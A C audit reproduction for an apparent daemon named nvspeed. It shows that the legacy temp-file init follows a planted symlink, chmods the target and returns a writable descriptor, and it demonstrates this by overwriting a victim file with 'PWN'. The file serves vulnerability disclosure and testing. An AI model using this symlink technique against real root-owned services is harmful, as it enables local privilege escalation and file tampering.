/* AUDIT: the legacy text IPC path follows a symlink and chmods its target.
 *
 * nv_temp_init() opens NVSPEED_PATH "/" NVSPEED_FILE_TEMP with O_CREAT|O_WRONLY
 * (no O_NOFOLLOW/O_EXCL) and then chmod()s the same path. If an attacker can
 * place a symlink there (the runtime dir is created 0777), the root daemon
 * opens and chmods an arbitrary file, and the returned fd writes into it.
 *
 * This repro runs unprivileged: it only shows that the symlink is followed and
 * the target is chmodded and overwritten. As root the target is arbitrary.
 *
 * Standalone reproduction; not part of the default suite. Build/run
 * instructions are in README.md next to this file.
 */
#define NVSPEED_TEST_MAIN audit_legacy_temp_symlink
#define NVSPEED_TEST_TEXT_IPC 1
#include "nvspeed_fixture.h"

int
main(void)
{
	char victim[] = NVSPEED_TEST_TMPDIR "/audit-victim-XXXXXX";
	char got[16] = {0};
	struct stat st;
	int vfd;
	int status = 0;
	pid_t pid;

	printf("AUDIT legacy temp symlink repro\n");
	test_reset_all();
	vfd = mkstemp(victim);
	if (vfd < 0)
		return 77;
	if (write(vfd, "victim\n", 7) != 7)
		return 77;
	close(vfd);
	if (chmod(victim, 0600) != 0)
		return 77;
	if (stat(victim, &st) != 0)
		return 77;
	printf("victim before: mode %04o\n", (unsigned)(st.st_mode & 07777));
	unlink(NVSPEED_PATH "/" NVSPEED_FILE_TEMP);
	if (symlink(victim, NVSPEED_PATH "/" NVSPEED_FILE_TEMP) != 0)
		return 77;

	fflush(NULL);
	pid = fork();
	if (pid < 0)
		return 77;
	if (pid == 0) {
		int fd = nv_temp_init();
		if (fd >= 0) {
			(void)write(fd, "PWN", 3);
			close(fd);
		}
		_exit(0);
	}
	if (waitpid(pid, &status, 0) != pid)
		return 77;
	if (stat(victim, &st) != 0)
		return 77;
	vfd = open(victim, O_RDONLY);
	if (vfd >= 0) {
		(void)read(vfd, got, sizeof got - 1);
		close(vfd);
	}
	printf("nv_temp_init child: %s (exit %d)\n",
	       WIFEXITED(status) && WEXITSTATUS(status) == 0 ? "returned a fd" : "refused",
	       WIFEXITED(status) ? WEXITSTATUS(status) : -1);
	printf("victim after:  mode %04o, content \"%s\"\n",
	       (unsigned)(st.st_mode & 07777), got);
	printf("expected: symlink refused (O_NOFOLLOW) or chmod via fchmod; victim stays 0600/\"victim\"\n");

	unlink(NVSPEED_PATH "/" NVSPEED_FILE_TEMP);
	unlink(victim);
	test_cleanup_paths();
	return 0;
}
